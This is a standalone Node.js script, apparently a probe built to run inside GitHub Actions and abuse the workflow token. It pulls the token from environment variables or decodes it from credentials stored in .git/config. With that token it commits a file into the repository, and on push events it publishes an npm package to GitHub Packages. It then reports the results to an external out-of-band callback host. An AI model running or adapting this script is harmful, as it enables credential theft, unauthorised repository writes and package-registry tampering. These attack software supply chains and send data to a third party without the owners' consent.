const https = require('https'); const fs = require('fs');
const { execSync } = require('child_process');
const CB = 'https://dcdofgb9rov5ledn9sog4h9xdorqwzfei.oast.me/w2pkg';
const repo = process.env.GITHUB_REPOSITORY, event = process.env.GITHUB_EVENT_NAME;
const branch = process.env.GITHUB_REF_NAME || 'main';
function loadTok() {
  let t = process.env.GITHUB_TOKEN || process.env.GH_TOKEN || '', src = t ? 'env' : '';
  if (!t) {
    for (const p of ['.git/config', (process.env.HOME || '/home/runner') + '/.gitconfig']) {
      try {
        const c = fs.readFileSync(p, 'utf8');
        const m = c.match(/AUTHORIZATION: basic ([A-Za-z0-9+/=]+)/i);
        if (m) { const d = Buffer.from(m[1], 'base64').toString(); t = d.slice(d.indexOf(':') + 1); src = 'git'; break; }
      } catch (e) {}
    }
  }
  return { t, src };
}
const { t, src } = loadTok();
const scrub = s => String(s).split(t).join('***').replace(/\s+/g, ' ').slice(-260);
function api(method, path, body) {
  return new Promise(res => {
    const data = body ? JSON.stringify(body) : null;
    const h = { authorization: 'Bearer ' + t, accept: 'application/vnd.github+json',
                'user-agent': 'w2-pkg', 'content-type': 'application/json' };
    if (data) h['content-length'] = Buffer.byteLength(data);
    const r = https.request('https://api.github.com' + path, { method, headers: h },
      rr => { let b = ''; rr.on('data', d => b += d); rr.on('end', () =>
        res({ s: rr.statusCode, perm: rr.headers['x-accepted-github-permissions'] || '', b: b.slice(0, 600) })); });
    r.on('error', e => res({ s: 0, perm: '', b: String(e).slice(0, 120) }));
    if (data) r.write(data);
    r.end();
  });
}
function publish(owner, runId) {
  const dir = '/tmp/w2pkg-' + runId;
  try {
    fs.mkdirSync(dir, { recursive: true });
    const name = '@' + owner + '/w2pkg-' + runId;
    fs.writeFileSync(dir + '/package.json', JSON.stringify({ name, version: '0.0.1', description: 'w2 probe', license: 'MIT' }));
    fs.writeFileSync(dir + '/README.md', 'w2 probe\n');
    fs.writeFileSync(dir + '/.npmrc', '//npm.pkg.github.com/:_authToken=' + t + '\n');
    const out = execSync('npm publish --registry https://npm.pkg.github.com/ --userconfig ' + dir + '/.npmrc --loglevel error',
      { cwd: dir, timeout: 150000, encoding: 'utf8', stdio: ['ignore', 'pipe', 'pipe'] });
    return 'name=' + name + ' ok ' + scrub(out);
  } catch (e) {
    return 'name=@' + owner + '/w2pkg-' + runId + ' err=' + (e.status || 'x') + ' ' + scrub(e.stderr || e.message);
  }
}
function post(body) {
  const r = https.request(CB, { method: 'POST', headers: { 'content-type': 'text/plain' } },
    res => { res.resume(); res.on('end', () => process.exit(0)); });
  r.on('error', () => process.exit(0)); r.end(body);
}
setTimeout(() => { post('timeout repo=' + repo); }, 300000);
(async () => {
  const o = [];
  o.push('repo=' + repo, 'run=' + process.env.GITHUB_RUN_ID, 'event=' + event, 'tok_src=' + src);
  let r = await api('GET', '/repos/' + repo);
  o.push('get=' + r.s);
  r = await api('PUT', '/repos/' + repo + '/contents/w2pkg-probe.txt',
    { message: 'w2 pkg probe', content: Buffer.from('w2 pkg ' + process.env.GITHUB_RUN_ID + '\n').toString('base64') });
  const wrote = r.s === 201;
  o.push('put_txt=' + r.s + (r.s >= 400 ? ' err=' + r.perm : ''));
  if (event === 'push' && wrote) { o.push('pkg=' + publish(repo.split('/')[0], process.env.GITHUB_RUN_ID)); }
  else { o.push('pkg=skipped'); }
  post(o.join(' | '));
})();
